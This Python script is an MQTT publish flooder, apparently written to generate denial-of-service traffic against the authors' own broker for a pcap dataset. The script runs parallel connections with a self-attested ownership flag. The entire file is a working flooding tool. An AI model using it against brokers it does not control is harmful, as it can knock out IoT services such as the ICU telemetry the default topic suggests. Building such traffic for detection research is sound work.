"""mqtt flood publisher attack for desired broker

This is to simulate a DDoS attack on our own broker to generate malicious traffic 
for a pcap file to make our dataset. It opens a desired number of connections on different threads
and begins to publish messages to the broker as fast as it can for a specified time. 
"""
import argparse, time, threading
import paho.mqtt.client as mqtt
from paho.mqtt.enums import CallbackAPIVersion

PORT = 1883
QOS = 0

def flooder(idx, args, stop_time, counter):
    c = mqtt.Client(CallbackAPIVersion.VERSION2, client_id = f"{args.client_label}{idx}")
    c.connect(args.broker, PORT, keepalive = 60)
    c.loop_start()
    payload = b"MQ-Qties" * args.size
    n = 0

    while time.time() < stop_time:
        c.publish(args.topic, payload, qos=QOS)
        n += 1

    c.loop_stop() 
    c.disconnect() 
    counter[idx] = n

def main():
    p = argparse.ArgumentParser(description="mqtt publish flooder for broker")
    p.add_argument("--broker", default="broker", help="broker hostname/IP")
    p.add_argument("--topic", default="icu/bed1/flood")
    p.add_argument("--duration", type=float, default=30, help="how long the attack runs")
    p.add_argument("--flooders", type=int, default=5, help="parallel connections")
    p.add_argument("--size", type=int, default=64, help="payload bytes")
    p.add_argument("--client-label", default="flooder-")
    p.add_argument("--broker-owner", action="store_true", help="required: confirms ownership of the broker")

    args = p.parse_args()
    if not args.broker_owner:
        p.error("Refusal to run without --broker-owner (confirm this is only pointed at the desired broker)")

    stop_time = time.time() + args.duration
    counter = {}
    threads = [threading.Thread(target=flooder, args=(i, args, stop_time, counter)) for i in range(args.flooders)]

    print(f"flood:  {args.flooders} flooders -> {args.broker}:{PORT} topic '{args.topic}' "
          f"for {args.duration}s (QoS: {QOS}, {args.size}B)", flush=True)
    
    start = time.time()
    for t in threads: t.start()
    for t in threads: t.join()
    total = sum(counter.values())
    elapsed = time.time() - start

    print(f"flood: done. {total} messages in {elapsed}. So {total/elapsed} msg/s", flush=True)

if __name__ == "__main__":
    main()